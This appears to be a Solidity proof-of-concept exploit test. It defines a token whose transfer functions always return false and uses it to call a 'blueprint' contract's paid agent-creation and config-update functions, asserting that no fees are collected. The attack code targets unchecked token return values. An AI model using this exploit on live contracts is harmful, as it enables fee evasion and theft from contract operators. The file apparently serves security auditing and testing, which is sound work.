// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FalseReturnToken_9015_L11_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return false;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return false;
    }
}

contract Exploit_9015_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        FalseReturnToken_9015_L11_r1 token = new FalseReturnToken_9015_L11_r1();
        _measureToken(address(token));

        address attacker = address(0xBEEF);
        _attacker(attacker);

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 100e18);

        vm.startPrank(attacker);
        for (uint256 i = 0; i < 3; i++) {
            bytes32 pid = bytes32(uint256(i + 1));
            bytes32 reqId = blueprint.createAgentWithToken(
                pid, "proposal", address(0x1234), "url", address(token)
            );
            blueprint.updateWorkerDeploymentConfig(
                address(token), pid, reqId, "config"
            );
        }
        vm.stopPrank();

        assertEq(
            token.balanceOf(blueprint.feeCollectionWalletAddress()),
            0,
            "fee should not be collected"
        );
    }
}
